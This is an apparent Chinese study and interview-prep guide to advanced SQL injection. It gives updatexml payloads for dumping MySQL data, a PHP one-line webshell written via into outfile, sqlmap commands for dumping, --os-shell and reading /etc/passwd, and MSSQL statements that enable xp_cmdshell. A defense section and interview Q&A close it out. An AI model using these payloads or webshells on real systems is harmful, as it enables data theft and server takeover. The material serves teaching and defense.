# SQL 注入进阶：脱库利用与数据库差异

> 一句话概述：确认注入点只是开始。进阶要掌握**固定脱库流程（库→表→字段→数据）**、三大数据库（MySQL/Access/MSSQL）的差异利用，以及**从注入到 GetShell（into outfile / SQLMap）**和防护手段。

## 一、核心速记（★重点）

- ★重点：MySQL 5.0+ 脱库核心——`information_schema` 系统库，记住三张表：`schemata`（库）、`tables`（表）、`columns`（字段）。
- ★重点（「面试高频」）：GetShell 三大硬性条件——**① MySQL 配置 `secure_file_priv=''`（开放读写）；② 知道网站绝对物理路径；③ 目标目录有写入权限**；加分项：root 高权限账号。
- ★重点：MSSQL 权限分级——**SA（可开 xp_cmdshell 执行命令）、DBO（差异备份写 Shell）、Public（只能脱库）**。
- ★重点：报错注入中 updatexml/extractvalue 单次 32 字符限制，`concat` 只支持单行，多行数据必须 `limit m,1` 逐行取。
- ★重点（「面试高频」）：SQL 注入最可靠防护是**参数化查询（预编译）**——SQL 结构固定，用户输入只作为值绑定，彻底杜绝拼接；其次是输入校验、最小权限、屏蔽报错、WAF。
- ★重点：MySQL 与 Access 核心区别——MySQL 5.0+ 有系统库可查表、可读写文件、能 GetShell；**Access 无系统库只能暴力猜解，且无法 GetShell**。

## 二、MySQL 脱库固定流程（5.0+）

### 标准五步

```sql
-- 1. 查版本/账号/库名（信息收集起点）
and updatexml(1,concat(0x7e,version(),0x7e),1)
and updatexml(1,concat(0x7e,user(),0x7e),1)
and updatexml(1,concat(0x7e,database(),0x7e),1)

-- 2. 爆表名（information_schema.tables，limit 逐行）
and updatexml(1,concat(0x7e,(select table_name from information_schema.tables
  where table_schema='库名' limit 0,1),0x7e),1)

-- 3. 爆字段（information_schema.columns，库名+表名双条件）
and updatexml(1,concat(0x7e,(select column_name from information_schema.columns
  where table_schema='库名' and table_name='表名' limit 0,1),0x7e),1)

-- 4. 读数据（单列单行）
and updatexml(1,concat(0x7e,(select 字段 from 库名.表名 limit 0,1),0x7e),1)
```

注意：`concat()` 只能拼单行，多行用 `limit 0,1 / 1,1 / 2,1` 逐条取；超长数据用 `substr()` 分段。

### MySQL 版本差异（「面试高频」）

- **5.0 以上**：有 `information_schema`，可查库表字段，脱库难度低。
- **5.0 以下**：无系统库，只能暴力猜解表名/字段名，难度极高。
- **5.5/5.6/5.7**：企业生产主流；5.6 后期修复 floor 报错注入。
- **8.0**：创建用户和授权拆成两步；新增 `TABLE` 语句和 `VALUES ROW()`；修复经典报错注入。

常用系统变量：`@@version`、`@@version_compile_os`、`@@datadir`、`@@hostname`。

## 三、into outfile 写入一句话木马（GetShell）

```sql
-- 写入文件（Windows 路径注意转义，用 \\ 或 /）
select '<?php @eval($_POST["x"]);?>' into outfile 'C:\\www\\shell.php'
-- 联合查询写入（2 字段模板）
union select 1,'<?php @eval($_POST["x"]);?>' into outfile '网站绝对路径/shell.php'
```

★重点三条件（必背）：

1. `secure_file_priv=''`（空值开放；NULL 则全局禁止读写）。
2. 网站绝对物理路径（phpinfo、报错信息、配置文件、探针文件、Git 泄露可拿）。
3. 目录有写权限。

失败排查：文件没生成（secure_file_priv 为 NULL / 账号无 FILE 权限）、工具连不上（密码错）、关键词被杀软/WAF 拦（做免杀）。

## 四、SQLMap 自动化（行业主流）

```bash
sqlmap -u "http://目标?id=1" --batch                    # 探测注入点
sqlmap -u "..." --dbs                                 # 枚举数据库
sqlmap -u "..." -D 库名 --tables                        # 枚举表
sqlmap -u "..." -D 库名 -T 表名 --columns               # 枚举字段
sqlmap -u "..." -D 库名 -T 表名 --dump                  # 导出数据
sqlmap -u "..." --os-shell                             # 尝试直接拿系统 Shell
sqlmap -u "..." --file-read "/etc/passwd"              # 读文件
sqlmap -u "..." --file-write "本地木马" --file-dest "目标路径"  # 写文件
```

`--os-shell` 原理：向网站目录写入"上传脚本 + 后门"两个临时 PHP 文件，落地交互式命令行；**前置条件**：MySQL root/高权限、secure_file_priv 开放、知道物理路径、支持 union、目录可写。

WAF 拦截时用 `--tamper` 指定编码脚本绕过。

## 五、Access 注入（老 ASP 站点）

- 特点：无系统库 → 表名/字段名只能**暴力猜解**；无法 GetShell；靠字典质量。
- 固定流程：单引号/`and 1=2` 探测 → `exists` 猜表名 → 猜字段名 → 猜长度 → `mid/asc` 逐字符猜数据 → 联合查询显错拿数据。
- Access union 强制规则：**末尾必须指定一张真实存在的表**（不能像 MySQL 写数字）。
- 工具：穿山甲（Pangolin）、啊D、Havij、SQLMap。

## 六、MSSQL（SQL Server）注入

### 三大权限（「面试高频」）

| 权限 | 能力 | 核心利用 |
| --- | --- | --- |
| **SA**（sysadmin） | 系统级最高权限 | 开启 `xp_cmdshell` 直接执行系统命令、建用户、开 3389 |
| **DBO**（数据库所有者） | 库级权限 | **差异备份 GetShell**（备份写一句话木马） |
| **Public**（公共） | 最低权限 | 只能报错/盲注脱库，拿密码后找后台二次渗透 |

### SA 提权语句（堆叠注入）

```sql
-- 开启 xp_cmdshell（4 条连用，分号分隔）
EXEC sp_configure 'show advanced options',1;RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;
-- 执行系统命令
EXEC master..xp_cmdshell 'whoami';
```

可进一步：创建用户、加入管理员组、写一句话木马、`xp_regwrite` 开启 3389。xp_cmdshell 被删时用 `sp_OACreate` COM 组件备选。

### 报错注入（MSSQL 高频）

原理：字符串与数字不允许对比，强制类型转换报错带出数据（如 `convert(int,@@version)`）。

### 库表引用格式

MSSQL：`库名..表名`（如 `master..sysdatabases`）；MySQL：`库名.表名`。

## 七、SQL 注入防护（「面试高频」）

按优先级：

1. **参数化查询/预编译（唯一根治）**：SQL 模板提前编译，结构固定，输入只作为值绑定，拼接失效（DVWA Impossible 级别的核心）。局限：动态表名/列名、order by 等场景无法直接用。
2. 输入强校验：数据类型判断、正则限制。
3. 特殊字符转义（黑名单，辅助，易绕过）。
4. 白名单校验（动态表名/列名场景）。
5. 数据库账户最小权限（就算注入也拖不了全库）。
6. 敏感数据加密存储。
7. 屏蔽详细数据库报错（废掉报错注入）。
8. 部署 WAF（流量层拦截）。

纵深防御：代码层预编译 + 输入校验 → 数据库层最小权限 → 流量层 WAF → 运维层定期渗透与日志审计。

## 八、面试问答（高频）

**Q1：MySQL 5.0 以上和以下注入有什么区别？**
答：5.0+ 有 information_schema 系统库，可查库表字段高效脱库；5.0 以下无系统库，只能暴力猜解表名字段名，难度极高。

**Q2：写 Shell 需要什么条件？**
答：MySQL 配置 secure_file_priv 为空开放读写、知道网站绝对物理路径、目标目录可写，最好 root 权限；用 `into outfile` 或 SQLMap --os-shell。

**Q3：MSSQL 的三大权限怎么利用？**
答：SA 开 xp_cmdshell 执行系统命令；DBO 用差异备份写 WebShell；Public 只能脱库拿密码，再找后台二次渗透。

**Q4：预编译为什么能防注入？有什么局限？**
答：预编译把 SQL 结构固定，用户输入只作为参数值绑定，不再是可执行的 SQL 片段；局限是动态表名、列名、排序字段等结构可变场景无法直接使用。

**Q5：Access 注入和 MySQL 注入最大区别？**
答：Access 无系统库只能猜解表名字段、不能 GetShell；MySQL 5.0+ 有系统库、可读写文件、可 GetShell。

## 九、记忆要点

- 脱库口诀：**版本账号库名起，tables 爆表、columns 爆字段、limit 逐行拿数据**。
- GetShell 口诀：**file_priv 开放 + 绝对路径 + 写权限，三缺一就白搭**。
- 数据库口诀：**MySQL 有系统库能写 Shell；Access 纯猜解；MSSQL 看权限，SA 跑命令、DBO 备份写、Public 慢慢脱**。
